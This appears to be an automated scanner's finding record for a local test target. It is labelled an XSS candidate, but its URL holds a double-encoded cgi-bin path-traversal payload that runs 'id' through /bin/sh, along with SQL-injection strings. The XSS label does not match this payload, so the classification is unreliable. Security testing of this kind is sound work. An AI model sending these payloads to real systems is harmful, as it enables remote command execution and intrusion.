# cand-0004-http-127-0-0-1-57752-cgi-bin-252e-252e-252e-252e
- class: XSS
- score: 0.835
- deterministic_evidence_score: 0.35
- surface: http://127.0.0.1:57752/cgi-bin/%252e%252e/%252e%252e/%252e%252e/%252e%252e/bin/sh?q=echo+Content-Type%3A+text%2Fplain%3B+echo%3B+echo+SAGE_CVE41773%3B+id&q=%27+OR+%271%27%3D%271&id=1%27
- parameter: id
- state: discovered

## Summary
XSS candidate from http_request: 1

## Missing Evidence
- none recorded

## Evidence Slices
- [evi-20261019131326-a17a97](evidence/01_evi-20261019131326-a17a97.json) tool=http_request score=0.35
- [evi-20261019131327-5901ea](evidence/02_evi-20261019131327-5901ea.json) tool=http_request score=0.35